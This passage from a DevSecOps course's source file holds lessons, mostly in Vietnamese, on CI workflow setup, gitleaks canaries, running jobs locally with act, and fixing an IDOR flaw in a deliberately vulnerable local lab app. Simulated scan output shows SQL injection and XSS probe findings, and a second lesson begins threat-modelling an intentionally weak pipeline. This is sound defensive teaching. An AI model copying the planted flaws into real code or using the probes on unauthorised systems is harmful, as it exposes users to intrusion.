          tar -xzf "$file" -C "$RUNNER_TEMP" gitleaks
      - name: Scan the whole history
        run: '"$RUNNER_TEMP/gitleaks" git --no-banner --redact .'</code></pre>
<p>Với bản fork PetClinic, chép tệp này vào <code>.github/workflows/lab-java.yml</code> <em>trong repo fork</em>:</p>
<p>Tệp <code>java-fork/lab-java.yml</code>:</p>
<pre><code class="language-yaml">name: lab-java
on:
  pull_request:
  workflow_dispatch:

permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-java@d1374f8ac74474200d16ef8ecee22c7ae7a51880 # v6.3.0
        with:
          distribution: temurin
          java-version: '17'
          cache: maven
      - run: ./mvnw -B -ntp -DskipTests package</code></pre>
<p>Nhìn khối <code>on:</code> của tệp: chỉ có <code>pull_request</code> và <code>workflow_dispatch</code> (nút chạy tay). Không có <code>push</code>, nên đẩy tệp lên xong <strong>không có gì tự chạy</strong>, kể cả khi đã bật Actions. Trước hết bật Actions trong tab <strong>Actions</strong> của fork, rồi đưa tệp lên <strong>nhánh mặc định</strong> của fork (nhánh GitHub mở ra đầu tiên, thường là <code>main</code>). Giả sử <code>dso-lab</code> và <code>spring-petclinic</code> nằm cạnh nhau:</p>
<pre><code class="language-bash">cd ../spring-petclinic
git switch main
mkdir -p .github/workflows
cp ../dso-lab/java-fork/lab-java.yml .github/workflows/
git add .github/workflows/lab-java.yml
git commit -m "ci: add lab-java"
git push origin main
cd ../dso-lab</code></pre>
<p>Sau đó khởi động nó bằng một trong hai cách:</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Cách A</span><span class="lz-t">Chạy tay</span><span class="lz-d">Fork → tab <strong>Actions</strong> → <strong>lab-java</strong> ở danh sách bên trái → <strong>Run workflow</strong> → chọn nhánh → <strong>Run workflow</strong>. Muốn có nút này, tệp phải nằm trên nhánh mặc định.</span></div>
<div class="lz-step"><span class="lz-k">Cách B</span><span class="lz-t">Pull request trong chính fork</span><span class="lz-d">Đẩy một nhánh mới có một thay đổi nhỏ rồi mở pull request. Kiểm <em>base repository</em> là <code>YOUR_NAME/spring-petclinic</code>, không phải <code>spring-projects/spring-petclinic</code>.</span></div></div>
<div class="callout warn"><p><strong>Chưa chạy trong bài — đạt khi:</strong> tab Actions của fork có một lượt chạy <strong>lab-java</strong> dấu tích xanh, job <code>build</code> thành công, và log của bước <code>./mvnw</code> kết thúc bằng <code>BUILD SUCCESS</code>. Tab này có thể liệt kê cả những workflow PetClinic mang sẵn; thứ cần xem ở đây là <code>lab-java</code>.</p></div>
<p>Quay lại <code>dso-lab</code>, lint cả hai tệp workflow:</p>
<pre><code class="language-bash">actionlint -no-color .github/workflows/lab.yml java-fork/lab-java.yml
shellcheck verify-download.sh</code></pre>
<div class="out">$ actionlint -no-color .github/workflows/lab.yml java-fork/lab-java.yml
exit code: 0
$ shellcheck verify-download.sh
exit code: 0</div>
<p>Im lặng cùng mã thoát 0 nghĩa là linter không có gì để nói. Bạn tin được sự im lặng đó chỉ vì bước 5 đã thấy chúng kêu. Lint không chạy workflow: cả hai tệp chưa được chạy trên runner GitHub nào cho bài này.</p>
<p><strong>act</strong> đọc tệp workflow của bạn và chạy job trong container Docker ngay trên máy bạn, như tổng duyệt trước buổi diễn thật. <code>act -l</code> chỉ liệt kê những gì sẽ chạy, chưa cần container nào:</p>
<pre><code class="language-bash">act -l</code></pre>
<div class="out">$ act -l
…
Stage  Job ID   Job name  Workflow name  Workflow file  Events           
0      target   target    lab            lab.yml        push,pull_request
0      secrets  secrets   lab            lab.yml        pull_request,push
exit code: 0</div>
<p>Máy soạn dùng bản 0.2.94. Dòng thay bằng “…” là thông báo khởi động. Trên chip Apple, act gợi ý thêm <code>--container-architecture linux/amd64</code>. Tạo tệp <code>.actrc</code> để act biết dùng ảnh nào đóng vai <code>ubuntu-24.04</code>:</p>
<p>Tệp <code>.actrc</code>:</p>
<pre><code class="language-text">-P ubuntu-24.04=catthehacker/ubuntu:act-24.04</code></pre>
<pre><code class="language-bash">act -n pull_request
act pull_request -j target</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (act cần Docker, máy soạn không dùng) — trên máy bạn, cần thấy:</strong> <code>-n</code> là chạy khô, không tạo container; lệnh thứ hai tải ảnh (nặng, chỉ lần đầu) và chạy job <code>target</code>. Bước cuối của job phải in <code>LAB OK</code>. act còn tải các action ghi ở <code>uses:</code> nên cần mạng. <strong>Đạt khi</strong> job chạy thành công tại máy, rồi sau khi đẩy thì thành công cả trong tab Actions.</p></div>
<table><thead><tr><th></th><th>act trên máy bạn</th><th>Runner của GitHub</th></tr></thead><tbody><tr><td>Máy</td><td>Một container Docker</td><td>Một máy ảo đầy đủ</td></tr>
<tr><td>Công cụ sẵn</td><td>Ảnh mặc định cố ý không đầy đủ</td><td>Bộ cài sẵn rất lớn</td></tr>
<tr><td>GITHUB_TOKEN</td><td>Không tự có</td><td>Tự tạo cho mỗi job</td></tr>
<tr><td>Dùng để</td><td>Phản hồi nhanh về cú pháp và bước shell</td><td>Phán quyết có giá trị</td></tr></tbody></table>
<div class="callout warn"><p>act thực thi mã của mọi action trong workflow ngay trên máy bạn, có quyền dùng Docker. Chỉ chạy workflow bạn đã đọc. Job cần bí mật thì đưa bí mật <strong>giả</strong>; act mặc định đọc tệp tên <code>.secrets</code>, vì thế <code>.gitignore</code> có dòng đó.</p></div>
<h3>Commit, đẩy lên, và khi có trục trặc</h3>
<pre><code class="language-bash">git add .
git commit -m "chore: add devsecops lab workflow"
git remote add origin https://github.com/YOUR_NAME/dso-lab.git
git push -u origin main</code></pre>
<p>Để <code>dso-lab</code> ở chế độ <strong>private</strong> (riêng tư): nó chứa mã cố ý có lỗ mà người khác có thể chép hoặc deploy nhầm. Repo riêng tư tính vào hạn mức phút Actions; hãy xem gói của bạn.</p>
<table><thead><tr><th>Triệu chứng</th><th>Nguyên nhân hay gặp</th><th>Làm gì</th></tr></thead><tbody><tr><td><code>server did not start</code></td><td>Cổng 20350 đang bận.</td><td><code>PORT=20351 node smoke.mjs --expect 3</code></td></tr>
<tr><td><code>No such built-in module: node:sqlite</code></td><td>Node quá cũ.</td><td>Cài Node 22.18 trở lên.</td></tr>
<tr><td>Cài rồi vẫn báo MISSING</td><td>Terminal chưa thấy PATH mới (danh sách thư mục nó dò lệnh).</td><td>Mở terminal mới; gõ tay lệnh hỏi phiên bản.</td></tr>
<tr><td><code>lab-java</code> không chạy dù đã bật Actions</td><td>Tệp không có sự kiện <code>push</code>.</td><td>Đưa tệp lên nhánh mặc định → Actions → lab-java → Run workflow, hoặc mở pull request trong chính fork (bước 9).</td></tr>
<tr><td>Fork không có lượt chạy nào</td><td>Chưa bật Actions cho fork.</td><td>Tab Actions → bật.</td></tr>
<tr><td>act bỏ qua job</td><td>Chưa gán ảnh cho nhãn runner.</td><td>Kiểm <code>.actrc</code>.</td></tr></tbody></table>
<h3>cuongthai.com hôm nay, và khi nào lab cỡ này là thừa</h3>
<p>Hôm nay cuongthai.com dựng ảnh Docker ở máy nhà, đẩy lên registry (kho chứa ảnh, ở đây là GHCR), và script <code>deploy-nha.sh</code> tráo container trên một VPS. GitHub Actions chạy lint và kiểm kiểu; bí mật nằm trong tệp <code>.env</code> trên máy chủ. Chưa có lab bảo mật riêng. Thứ bài này cho nó dùng được ngay: một danh sách phiên bản công cụ ghi thành văn bản, và một canary chứng minh phép kiểm vẫn còn nổ.</p>
<p>Không phải dự án nào cũng cần <strong>hết</strong> từng này. Với một ứng dụng một người làm trên một VPS, khởi đầu hợp lý là quét bí mật cộng kiểm thư viện trong CI. Thêm SAST khi mã lớn lên hoặc có người khác cùng viết, thêm DAST khi có môi trường thử bỏ đi được, thêm ký số khi có ai ngoài bạn dùng ảnh của bạn. act là tuỳ chọn: đẩy lên một nhánh mà phản hồi đủ nhanh thì bỏ qua nó.</p>
<h3>Ở công ty làm thế nào</h3>
<p>Tuần đầu làm intern DevOps, thường bạn <em>không</em> được chọn công cụ. Bạn nhận một laptop, một tài liệu cài đặt, và đường ống đã có sẵn, có thể là Jenkins, GitLab hay Azure DevOps vì khách đã chọn. Những thói quen nên nhận ra:</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Phiên bản</span><span class="lz-v">Phiên bản công cụ được chốt trong repo hoặc trong ảnh runner dùng chung, để máy nào cũng ra cùng phán quyết.</span></div>
<div class="lz-layer"><span class="lz-k">Nguồn tải</span><span class="lz-v">Nhiều công ty chỉ cho tải qua kho nội bộ, cài phần mềm có thể phải được duyệt. Hỏi trước khi cài lên laptop công ty.</span></div>
<div class="lz-layer"><span class="lz-k">Quyền quét</span><span class="lz-v">Không được quét hệ thống của khách khi chưa có đồng ý bằng văn bản. DAST chạy trên môi trường đã thoả thuận cho kiểm thử.</span></div>
<div class="lz-layer"><span class="lz-k">Đường ống</span><span class="lz-v">Token quyền tối thiểu, action ghim SHA, runner dùng một lần, bí mật lấy lúc chạy (ví dụ qua OIDC) thay vì cất sẵn.</span></div>
<div class="lz-layer"><span class="lz-k">Cảnh báo</span><span class="lz-v">Chỉ lỗi mới và nghiêm trọng mới chặn; phần còn lại được theo dõi có người nhận và hạn. Ngoại lệ có ngày hết hạn và người duyệt.</span></div></div>
<p>Một câu hỏi tuần đầu nên hỏi mentor: “Làm sao mình biết các phép kiểm bảo mật đang thật sự chạy trên repo này ạ?” Đó là ý tưởng canary, nói cho lịch sự. Phần con người sẽ học ở <a href="/courses/devsecops/learn?lessonSlug=dso-1-4-champions">bài 1.4 (security champion)</a>; luật của cổng ở <a href="/courses/devsecops/learn?lessonSlug=dso-9-2-cong">bài 9.2</a>.</p>
<h3>Phỏng vấn viên sẽ hỏi</h3>
<div class="callout ok"><p><strong>Intern/fresher — “Em tập kiểm thử bảo mật ở đâu?”</strong></p><p>Trên ứng dụng cố ý có lỗ do em tự chạy, chỉ mở ở 127.0.0.1, dữ liệu giả; không bao giờ trên hệ thống em chưa được phép.</p><p><strong>Hỏi tiếp:</strong> Vì sao chỉ mở 127.0.0.1? Vì nếu không, người cùng mạng dùng được ứng dụng có lỗ đó.</p><p><strong>Lỗi hay gặp:</strong> Kể một trang web thật mình đã “thử một chút”.</p></div>
<div class="callout ok"><p><strong>Intern/fresher — “Máy quét báo không có gì. Vậy là an toàn?”</strong></p><p>Không. Nó chỉ nghĩa là bộ quy tắc không thấy gì trong phần nó đã nhìn. Em kiểm nó có chạy không, trên tệp nào, quy tắc nào, và giữ một canary cài sẵn.</p><p><strong>Hỏi tiếp:</strong> Xanh nhầm bằng cách nào? Cấu hình riêng thay mất quy tắc mặc định, quét nhầm thư mục, hoặc script nuốt mã thoát.</p><p><strong>Lỗi hay gặp:</strong> Nói “xanh là an toàn”.</p></div>
<div class="callout ok"><p><strong>1–2 năm — “Thêm một công cụ bên thứ ba vào CI cho an toàn thế nào?”</strong></p><p>Ghim đúng phiên bản, digest hoặc SHA commit; kiểm checksum và chữ ký; cho job quyền tối thiểu, không đưa bí mật nó không cần; cập nhật có chủ đích.</p><p><strong>Hỏi tiếp:</strong> Vì sao chỉ checksum chưa đủ? Ai tráo được tệp thì có thể tráo luôn danh sách checksum.</p><p><strong>Lỗi hay gặp:</strong> Dùng tag mới nhất cho “lúc nào cũng có bản vá”.</p></div>
<div class="callout ok"><p><strong>3+ năm — “Một công cụ quét mình đang dùng bị cài mã độc. Làm gì trước?”</strong></p><p>Dừng các lượt chạy liên quan; liệt kê đường ống nào đã chạy bản độc trong khung giờ phơi nhiễm; xoay mọi bí mật các job đó đọc được; rồi soát log xem bí mật bị dùng chưa, và ghim bản an toàn.</p><p><strong>Hỏi tiếp:</strong> Vì sao xoay trước rồi mới điều tra? Điều tra tốn thời gian, mà trong lúc đó bí mật bị lấy vẫn dùng được.</p><p><strong>Lỗi hay gặp:</strong> Chỉ nâng phiên bản công cụ rồi đóng ticket.</p></div>
<h3>🧪 Thực hành (15–20 phút)</h3>
<p>Bắt đầu từ lab đã dựng ở trên: <code>dso-lab</code> đã commit và đẩy lên repo private của bạn, và <code>app/handlers.mjs</code> đang là bản hỏng.</p>
<div class="callout ok"><ol><li>Chạy <code>node check-tools.mjs</code>; cài những thứ còn MISSING mà máy bạn cho phép, rồi điền phiên bản vào <code>tools.json</code>. Commit riêng tệp này <strong>ngay bây giờ</strong>: <code>git add tools.json</code> rồi <code>git commit -m "chore: pin tool versions"</code>.</li><li>Chạy <code>node canary-secrets.mjs</code>. Rồi thêm mục thứ năm vào <code>configs</code>: quy tắc riêng với <code>useDefault = false</code> dưới <code>[extend]</code>. Đoán kết quả trước khi chạy.</li><li>Chạy <code>node smoke.mjs --expect 3</code>, chỉ vá lỗi IDOR trong <code>app/handlers.mjs</code>, rồi chạy <code>node smoke.mjs --expect 2</code>.</li><li>Commit bản vá <strong>riêng</strong>: <code>git commit app/handlers.mjs -m "fix: idor"</code>. Rồi <code>git push</code>, mở tab Actions và đọc log cả hai job. Job <code>target</code> lúc này phải đỏ, vì nó chờ 3 lỗi.</li><li>Chỉ đảo bản vá bằng <code>git revert --no-edit HEAD</code> (một commit mới làm ngược lại commit gần nhất), rồi <code>git push</code> lần nữa.</li></ol><p><strong>Đạt khi:</strong> <code>check-tools.mjs</code> cho thấy gitleaks, ShellCheck, actionlint đã cài; bước 3 in <code>expected 2, found 2 -&gt; LAB OK</code>; cả hai job xanh sau khi revert; và <code>tools.json</code> vẫn còn các phiên bản bạn đã điền.</p></div>
<p>Vì sao phải hai commit: <code>git revert HEAD</code> đảo <em>mọi thứ</em> nằm trong commit gần nhất. Nếu phiên bản và bản vá chung một commit, revert sẽ xoá luôn các phiên bản vừa điền.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Commit 1</span><span class="lz-t">ghim phiên bản</span><span class="lz-d">Chỉ <code>tools.json</code>. Được giữ lại.</span></div>
<div class="lz-step"><span class="lz-k">Commit 2</span><span class="lz-t">fix: idor</span><span class="lz-d">Chỉ <code>app/handlers.mjs</code>. Đẩy lên → <code>target</code> đỏ.</span></div>
<div class="lz-step"><span class="lz-k">Commit 3</span><span class="lz-t">đảo commit 2</span><span class="lz-d">Lỗi quay lại, phiên bản vẫn còn. Đẩy lên → xanh.</span></div></div>
<h4>Lời giải (làm xong mới đọc)</h4>
<p><strong>Bước 2.</strong> Mục thứ năm, đặt ngay trên dòng <code>broken config file</code>:</p>
<pre><code class="language-javascript">  'useDefault = false': &#96;[extend]&#92;nuseDefault = false&#92;n&#92;n&#36;{ownRule}&#96;,</code></pre>
<div class="out">$ node canary-secrets.mjs
built-in rules           exit=1  1 finding(s)
own config, no [extend]  exit=0  0 finding(s)
own config + useDefault  exit=1  1 finding(s)
useDefault = false       exit=0  0 finding(s)
broken config file       exit=1  no report
exit code: 0</div>
<p>Dòng mới là <code>useDefault = false</code>: mã thoát 0, 0 phát hiện. Quy tắc mặc định không được nạp, nên chỉ còn quy tắc của bạn, mà <code>LABFLOW_…</code> (chữ đó kèm 8 chữ số) không khớp token giả. Quét ra xanh trong khi token vẫn nằm trong tệp, giống hệt dòng 2.</p>
<p><strong>Bước 3.</strong> Vá IDOR chỉ sửa một hàm. Thêm chủ sở hữu vào điều kiện và truyền <code>userId</code> vào:</p>
<pre><code class="language-javascript">export function getBooking(db, id, userId) {
  return db.prepare('SELECT id, room, user_id, note FROM bookings WHERE id = ? AND user_id = ?').get(id, userId);
}</code></pre>
<div class="out">$ node smoke.mjs --expect 2
MÔ PHỎNG (không phải OWASP ZAP thật) — quy tắc theo owasp.org/www-project-top-ten
normal search "Lab" -&gt; ["Lab 301","Lab 402"]
FOUND  SQL injection  rooms returned: ["Lab 301","Lab 402","Server room"]
FOUND  reflected XSS  body: &lt;h1&gt;Results for &lt;i data-probe&gt;&lt;/h1&gt;
clean  IDOR           user 1 reads booking 2 -&gt; HTTP 404
2 finding(s)
expected 2, found 2 -&gt; LAB OK
exit code: 0</div>
<p>Lượt đặt số 2 thuộc người dùng 2. Khi người dùng 1 hỏi nó, <code>WHERE id = ? AND user_id = ?</code> không khớp dòng nào, nên máy chủ trả 404. Hai lỗi kia chưa đụng tới, vì thế còn 2 phát hiện.</p>
<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">Fork (bản sao kho)</span><span class="v">Bản sao kho của người khác dưới tài khoản của bạn.</span></div>
<div class="kv"><span class="k">Pin (ghim)</span><span class="v">Chốt đúng một phiên bản, digest hoặc commit thay vì một cái tên có thể dời.</span></div>
<div class="kv"><span class="k">Checksum (mã băm)</span><span class="v">Dấu vân tay của nội dung tệp.</span></div>
<div class="kv"><span class="k">Signature (chữ ký số)</span><span class="v">Giá trị riêng tạo từ dữ liệu bằng khoá riêng, kiểm bằng khoá công khai.</span></div>
<div class="kv"><span class="k">Canary (lỗi cài làm mồi)</span><span class="v">Lỗi cố ý cài để chứng minh phép kiểm còn nổ.</span></div>
<div class="kv"><span class="k">Target (mục tiêu, bia tập)</span><span class="v">Ứng dụng bạn được phép tấn công.</span></div>
<div class="kv"><span class="k">Runner (máy chạy job)</span><span class="v">Máy thực thi một job của workflow.</span></div>
<div class="kv"><span class="k">Exit code (mã thoát)</span><span class="v">Con số chương trình trả về; 0 là thành công với CI.</span></div></div>
<h3>📌 Tóm tắt</h3>
<ul><li>Lab có bốn góc: repo mẫu, máy quét, bia tập ở 127.0.0.1, và workflow.</li><li>Chỉ dữ liệu giả, khoá giả; chỉ mục tiêu bạn sở hữu.</li><li>Công cụ bảo mật cũng là chuỗi cung ứng: ghi phiên bản, kiểm tệp tải, ghim.</li><li>Cài được chưa phải chạy đúng: canary cho thấy máy quét có báo thật.</li><li>Test bảo mật cần phép đối chứng, nếu không thì “chặn sạch” cũng trông như đã vá.</li><li>act là tổng duyệt; runner thật mới là phán quyết.</li></ul>
<p>Tiếp theo: <a href="/courses/devsecops/learn?lessonSlug=dso-0-2-lab">Lab chương 0 + Mốc dự án 0</a>. Liên quan: <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">bảo mật chuỗi cung ứng trên GitHub Actions</a> và <a href="/courses/docker/learn?lessonSlug=dk-3-2-tag-digest">tag thì di chuyển, digest thì không</a>.</p>
<a class="link-card" href="https://github.com/spring-projects/spring-petclinic" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Spring PetClinic</span><span class="lc-sub">Repo mẫu để fork: cách chạy và phiên bản Java cần có.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/pull-requests/collaborating-with-pull-requests/working-with-forks/fork-a-repo" target="_blank" rel="noopener">
  <span class="lc-ico">🍴</span>
  <span class="lc-body"><span class="lc-title">GitHub — Fork a repository</span><span class="lc-sub">Cách fork và giữ fork đồng bộ.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">GitHub — Events that trigger workflows</span><span class="lc-sub">Có mục về workflow trong repo fork.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Cài đặt, lệnh, cấu hình và ghi chú tình trạng dự án.</span></span>
</a>
<a class="link-card" href="https://docs.semgrep.dev/getting-started/quickstart-ce" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">Semgrep — Quickstart</span><span class="lc-sub">Cài và quét không cần tài khoản.</span></span>
</a>
<a class="link-card" href="https://trivy.dev/docs/latest/getting-started/installation/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Trivy — Installation</span><span class="lc-sub">Các đường cài chính thức theo hệ điều hành.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-69fq-xp46-6x23" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">GHSA-69fq-xp46-6x23</span><span class="lc-sub">Vụ Trivy tháng 3/2026: bản bị ảnh hưởng và cách khắc phục.</span></span>
</a>
<a class="link-card" href="https://oss.anchore.com/docs/installation/syft/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">Syft — Installation</span><span class="lc-sub">Lệnh cài chính thức, gồm cả Windows.</span></span>
</a>
<a class="link-card" href="https://docs.sigstore.dev/logging/overview/" target="_blank" rel="noopener">
  <span class="lc-ico">📒</span>
  <span class="lc-body"><span class="lc-title">Sigstore — Rekor transparency log</span><span class="lc-sub">Sổ công khai là gì, đọc trước khi ký thứ gì.</span></span>
</a>
<a class="link-card" href="https://docs.sigstore.dev/cosign/system_config/installation/" target="_blank" rel="noopener">
  <span class="lc-ico">✍️</span>
  <span class="lc-body"><span class="lc-title">cosign — Installation</span><span class="lc-sub">Cài cosign và kiểm chính nó.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">Những phép kiểm trên tệp workflow.</span></span>
</a>
<a class="link-card" href="https://shellcheck.net/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">ShellCheck</span><span class="lc-sub">Dán script vào và học từng cảnh báo.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-juice-shop/" target="_blank" rel="noopener">
  <span class="lc-ico">🧃</span>
  <span class="lc-body"><span class="lc-title">OWASP Juice Shop</span><span class="lc-sub">Bia tập viết bằng Node.js.</span></span>
</a>
<a class="link-card" href="https://github.com/WebGoat/WebGoat" target="_blank" rel="noopener">
  <span class="lc-ico">🐐</span>
  <span class="lc-body"><span class="lc-title">OWASP WebGoat</span><span class="lc-sub">Bia tập viết bằng Java, kèm cảnh báo an toàn.</span></span>
</a>
<a class="link-card" href="https://nektosact.com/installation/index.html" target="_blank" rel="noopener">
  <span class="lc-ico">🎬</span>
  <span class="lc-body"><span class="lc-title">act — Installation</span><span class="lc-sub">Cài act trên từng hệ điều hành.</span></span>
</a>
<a class="link-card" href="https://nektosact.com/usage/runners.html" target="_blank" rel="noopener">
  <span class="lc-ico">🖥️</span>
  <span class="lc-body"><span class="lc-title">act — Runners</span><span class="lc-sub">Các cỡ ảnh và khác biệt với runner GitHub.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.2 — 🧪 Lab 0: threat-model and harden a weak pipeline + 🛠 Project milestone 0|||0.2 — 🧪 Lab 0: mô hình đe doạ và siết một đường ống yếu + 🛠 Mốc dự án 0",
      slug: "dso-0-2-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Lab chương 0: đo đường nền một đường ống cố ý yếu, viết mô hình đe doạ, sửa rủi ro nặng nhất, cài lỗi thử phép soát, rồi làm cho dự án của bạn.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 0 · Lesson 0.2 · 🧪 Lab 0 + 🛠 Project milestone 0</span>
<h2>Before you add another scanner, write down who can touch your pipeline</h2>
<p class="lead">You get a small repository whose pipeline is deliberately weak. You measure it, write its threat model, fix the worst risks, prove your checks still fire, and then do the same for your own project.</p>
<p>Plan for one long evening or two short ones. The lab needs Node.js 22.18 or newer, Git, gitleaks, actionlint and ShellCheck, installed as in <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab setup 0.1</a>. Output boxes come from the authoring machine (macOS arm64, Node 26.8.1, gitleaks 8.30.1, actionlint 1.7.12, shellcheck 0.11.0); your commit ids and times will differ.</p>
<h3>The situation: your first task on the LabFlow team</h3>
<p>This story is made up. You join the team that builds LabFlow (booking lab rooms and borrowing equipment). Your mentor says: “Do not install anything yet. Tell me how code gets from a laptop to the server, who can change each step, and what would hurt us most. Then close the worst holes and show me proof.”</p>
<p>Think of a school building. Before buying cameras, you draw the floor plan, mark every door, write who holds each key and where the safe is. A <strong>threat model</strong> is that drawing plus the list of what could go wrong. For a <strong>pipeline</strong> (the chain of automatic steps from code to server), the doors are the places where somebody can change what ends up running.</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Web Security 0.2 — threat modelling in 20 minutes</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-6-4-be-mat">GitHub Actions 6.4 — the whole attack surface</a>: name what you protect and who could reach it. This lab applies that only to the pipeline, and requires an owner, a control and a proof for each risk. Formal methods will be taught in <a href="/courses/threat-modeling">Threat Modeling</a> (being written).</p></div>
<p>What chapter 0 gave you, and where each piece is used tonight:</p>
<table><thead><tr><th>Lesson</th><th>Idea</th><th>Used in this lab</th></tr></thead><tbody><tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">0.8</a></td><td>The build chain has several links an attacker can poison; revoke a leaked secret first</td><td>Drawing the links; the rotation plan</td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-9-bat-dau-hoc-xong">0.9</a></td><td>A gate is real only if the release really waits for it; exceptions expire</td><td>needs:, accepted risks with a date</td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">0.1</a></td><td>A silent scanner proves nothing without a canary</td><td>The nine planted flaws</td></tr></tbody></table>
<h3>Four questions for every link</h3>
<p>Walk the pipeline one link at a time and ask the same four questions. Write the answers down; an answer that stays in your head cannot be reviewed.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Question 1</span><span class="lz-t">What do we protect?</span><span class="lz-d">An <strong>asset</strong>: user data, deploy keys, the image that will run.</span></div>
<div class="lz-step"><span class="lz-k">Question 2</span><span class="lz-t">Who can change it?</span><span class="lz-d">Name people and machines, including outsiders who can open a pull request.</span></div>
<div class="lz-step"><span class="lz-k">Question 3</span><span class="lz-t">What can go wrong?</span><span class="lz-d">A <strong>threat</strong>: one concrete sentence, not “gets hacked”.</span></div>
<div class="lz-step"><span class="lz-k">Question 4</span><span class="lz-t">What stops it, and how do we know?</span><span class="lz-d">A <strong>control</strong> (the thing that blocks) and its <strong>evidence</strong> (output you can show).</span></div></div>
<p>A typical small pipeline has six links. Real, named incidents are attached to some of them so the drawing is not abstract:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">L1 — Laptop and commit</div><div class="lz-nsub">Local .env files and keys can slip into history.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">L2 — Repository and pull request</div><div class="lz-nsub">Who may push to main; who may open a pull request. In xz-utils (March 2024) a backdoor shipped in the project’s own release files.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">L3 — Workflow and runner</div><div class="lz-nsub">The runner (the machine executing the job) holds secrets. Ultralytics (12/2024): a GitHub Actions workflow was taken over, then the PyPI publishing token.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">L4 — Third-party actions and downloaded scripts</div><div class="lz-nsub">Codecov (2021): a script that CI jobs downloaded was modified and sent environment variables out.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">L5 — Registry</div><div class="lz-nsub">Whoever holds a push token decides what the server will pull.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">L6 — Server and CI server</div><div class="lz-nsub">If a client uses Jenkins, its controller is a link too: CVE-2024-23897 (advisory of 24/01/2024, Critical) allowed reading arbitrary files through the built-in CLI.</div></div></div></div>
<p>You cannot fix everything tonight, so you rank. In this course each threat gets <strong>likelihood</strong> (how easily it happens, 1–3) and <strong>impact</strong> (how badly it hurts, 1–3), and score = likelihood × impact. This is a classroom convention to force a discussion, not an industry standard and not CVSS.</p>
<table><thead><tr><th>Score</th><th>Meaning in this lab</th><th>Allowed status</th></tr></thead><tbody><tr><td>6, 9</td><td>Handle now</td><td>closed (with evidence) or accepted (approver + expiry date)</td></tr>
<tr><td>3, 4</td><td>Plan it</td><td>open is allowed, but it needs an owner</td></tr>
<tr><td>1, 2</td><td>Note it</td><td>open</td></tr></tbody></table>
<h3>The task and its requirements</h3>
<ol><li><strong>Baseline first.</strong> Build the starter repository, run the checks, and keep their output before editing anything.</li>
<li><strong>Draw the pipeline</strong> with at least 5 links; for each, who can change it and which secrets live there.</li>
<li><strong>Write docs/threat-model.yml</strong>: at least 3 assets and 6 threats, each with score, control, proof, owner and status. No score of 6 or more may stay open.</li>
<li><strong>Fix the workflow and the deploy script</strong> until actionlint, shellcheck and the home-made checker are all silent.</li>
<li><strong>Write docs/rotation.md</strong> for the leaked token: what you do, in what order, who is told.</li>
<li><strong>Canary</strong> (planted flaw): put at least 5 flaws back, one at a time, and write down what no check catches.</li>
<li><strong>Be honest</strong>: list what you have NOT proven.</li></ol>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Measure</span><span class="lz-d">Baseline output saved.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Model</span><span class="lz-d">Links, threats, ranking.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Fix the top</span><span class="lz-d">Highest scores first.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Attack your checks</span><span class="lz-d">Canary on a copy.</span></div>
